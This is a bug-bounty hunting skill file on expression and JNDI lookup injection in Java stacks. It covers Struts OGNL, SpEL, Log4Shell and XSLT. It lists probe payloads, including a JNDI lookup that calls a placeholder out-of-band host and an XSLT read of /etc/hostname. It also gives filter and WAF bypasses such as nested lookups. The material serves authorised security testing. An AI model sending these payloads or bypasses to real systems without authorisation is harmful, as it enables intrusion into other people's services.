---
name: hunt-expression-injection
description: Hunting skill for expression and lookup injection in Java and JVM stacks — EL and Jakarta EL, OGNL (Struts, Confluence), SpEL (Spring), MVEL, JEXL, Groovy and Nashorn script engines, Velocity, Log4j JNDI lookups (Log4Shell) and other JNDI sinks in configuration fields, and XSLT with document() and extension functions. Covers out-of-band detection with per-field callback hostnames, arithmetic probes per evaluator, known framework CVEs on unpatched hosts, and the evaluator APIs to grep in source. Built from 30 cited HackerOne reports in the class plus OGNL, JNDI and XSLT research write-ups. Use when the target runs Java (Struts, Spring, Confluence, Solr, Kafka Connect, JSF) or exposes stylesheets, rule engines or expression fields. Template files are hunt-ssti; serialized objects are hunt-deserialization.
sources: hackerone_public, kb_corpus, pentesterland, cve_database
report_count: 30
---

## Crown Jewel Targets

- **Logging paths of Java services** — every header, username and search term that gets logged (Log4Shell).
- **Struts and Confluence** — OGNL CVEs remain on internal and acquired hosts years later.
- **Spring applications** — SpEL in `@Value`, routing expressions, Spring Cloud Function and Gateway, error messages.
- **Rule, workflow and formula features** — "custom expression", "condition", "computed field", alert rules: often MVEL, JEXL, SpEL or Groovy underneath.
- **Data platforms** — Solr, Kafka Connect, Elasticsearch scripting, Jenkins script console.
- **XML pipelines** — report generators, SAML processors, document converters applying XSLT.

## Attack Surface Signals

- `X-Powered-By`, `JSESSIONID`, `.action`/`.do` URLs (Struts), `/rest/` and `/pages/` (Confluence), `/actuator` (Spring).
- Fields documented as accepting expressions: `${...}`, `#{...}`, `%{...}`, `*{...}`.
- Error messages echoing an expression parse error.
- Upload or URL fields for `.xsl`/`.xslt`, or `xml-stylesheet` processing instructions honoured.
- Version banners matching a KEV entry (`cbh kb cve CVE-...`).

## Step-by-Step Hunting Methodology

1. **Fingerprint the stack** and look up its CVEs: `cbh kb search "struts ognl" --kind cve`, then `cbh kb cve <id>` for exploit and template counts. Known CVEs on unpatched hosts are most of the paid reports.
2. **Out-of-band first.** Plant `${jndi:dns://<field-id>.oob.yours.example/x}` in each header and input with a distinct id; a DNS callback names the logged field without executing anything.
3. **Arithmetic probes per evaluator.** Send `${7*7}`, `#{7*7}`, `%{7*7}`, `*{7*7}`, `${{7*7}}` and look for `49`. Different delimiters identify the engine.
4. **Engine confirmation, harmless.** Read a property instead of running a command: `${T(java.lang.System).getProperty('java.version')}` (SpEL), `%{@java.lang.System@getProperty('java.version')}` (OGNL).
5. **Configuration sinks.** Any field that names a class, a JNDI name, a JDBC URL, or a JAAS module (`hunt-cicd`, data connectors) is a lookup sink.
6. **XSLT.** Where a stylesheet is accepted, test `document('file:///etc/hostname')`, `unparsed-text()`, and `system-property('xsl:vendor')` to fingerprint the processor.
7. **Stop at proof.** Report on a property read or callback. Do not run commands on production hosts without explicit program permission.

## Payload & Detection Patterns

### Delimiter and engine probes
```
${7*7}      EL, SpEL (some), Velocity-like, Log4j lookup syntax
#{7*7}      SpEL, JSF EL
%{7*7}      OGNL (Struts tags)
*{7*7}      Thymeleaf selection (SpEL)
${{7*7}}    double evaluation
```

### Harmless confirmation
```
SpEL   ${T(java.lang.System).getProperty('java.version')}
OGNL   %{@java.lang.System@getProperty('java.version')}
EL     ${pageContext.request.serverName}
Log4j  ${jndi:dns://<id>.oob.yours.example/a}   ${java:version} (where lookups echo)
XSLT   <xsl:value-of select="system-property('xsl:vendor')"/>
```

### Source sinks to grep (white-box)
```
SpelExpressionParser.parseExpression   Ognl.getValue / OgnlUtil   MVEL.eval / MVEL.compileExpression
JexlEngine.createExpression            ELProcessor.eval / ExpressionFactory.createValueExpression
GroovyShell.evaluate / ScriptEngine.eval   InitialContext.lookup   TransformerFactory.newTransformer
```

## Common Root Causes

- User input concatenated into an expression string instead of passed as a variable.
- Frameworks evaluating values twice (tag attributes, error messages, redirect targets).
- Logging libraries with lookups enabled by default.
- Features that expose an evaluator by design without a sandbox or with a bypassable one.
- XSLT processors with file, network and extension functions enabled.

## Bypass Techniques

- Lookup filters on `jndi:` → nested lookups (`${${lower:j}ndi:...}`), alternate protocols (`dns`, `rmi`, `ldaps`).
- Blocked `T(` or `@` → reflection through `getClass().forName(...)`.
- WAF on request body → headers that are logged but not inspected (`hunt-waf-bypass`).
- OGNL sandbox → published sandbox-bypass research for the exact version.

## Gate 0 Validation

1. Prove evaluation with arithmetic, a property read or an out-of-band DNS callback carrying your field id.
2. Name the engine and, for known CVEs, the version and CVE id.
3. No command execution, file writes or outbound LDAP class loading on production without explicit permission.
4. Report every host you confirmed; programs often have many unpatched instances.

## Real Impact Examples

### Scenario A: logged header to RCE
A service logged a request header with a vulnerable Log4j; a JNDI lookup in that header produced a callback and remote code execution (<https://hackerone.com/reports/1425474>).

### Scenario B: connector configuration as a JNDI sink
A data connector accepted a JAAS configuration naming `JndiLoginModule`, turning a configuration field into remote code execution (<https://hackerone.com/reports/1529790>).

## Related Skills & Chains

- `hunt-ssti` — template files and server-side template engines.
- `hunt-deserialization` — gadget chains reached after a JNDI lookup.
- `hunt-springboot` — actuator, SpEL in Spring components.
- `hunt-xxe` — XML parsers; XSLT shares the pipeline.
- `cve-exposure-triage`, `kb-precedent-search` — known CVEs with exploits and templates.
- `whitebox-code-audit` — grepping evaluator sinks in source.
